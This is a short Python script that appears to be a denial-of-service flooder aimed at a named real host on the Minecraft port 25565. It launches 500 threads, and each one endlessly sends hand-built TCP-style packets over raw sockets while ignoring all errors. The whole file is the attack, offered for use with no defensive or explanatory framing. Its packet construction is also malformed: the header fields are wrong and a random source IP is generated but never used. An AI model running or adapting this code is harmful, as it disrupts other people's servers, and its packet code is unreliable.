import socket
import threading
import random
import struct

target_ip = 'arellium.falixsrv.me'
target_port = 25565

def craft_packet(src_ip, src_port, dst_ip, dst_port):
    packet = b''
    packet += struct.pack('!BB', 0x00, 0x00)  # packet type
    packet += struct.pack('!H', src_port)  # source port
    packet += struct.pack('!H', dst_port)  # destination port
    packet += struct.pack('!I', random.randint(1, 65535))  # sequence number
    packet += struct.pack('!I', random.randint(1, 65535))  # acknowledgement number
    packet += struct.pack('!B', 0x50)  # data offset
    packet += struct.pack('!B', 0x00)  # reserved
    packet += struct.pack('!H', 0x0000)  # window size
    packet += struct.pack('!H', 0x0000)  # checksum
    packet += struct.pack('!H', 0x0000)  # urgent pointer
    packet += struct.pack('!I', random.randint(1, 65535))  # source IP
    packet += struct.pack('!I', random.randint(1, 65535))  # destination IP
    return packet

def attack():
    while True:
        try:
            src_ip = '.'.join(str(random.randint(1, 255)) for _ in range(4))
            src_port = random.randint(1, 65535)
            packet = craft_packet(src_ip, src_port, target_ip, target_port)
            s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
            s.sendto(packet, (target_ip, target_port))
            s.close()
        except:
            pass

for i in range(500):
    thread = threading.Thread(target=attack)
    thread.start()
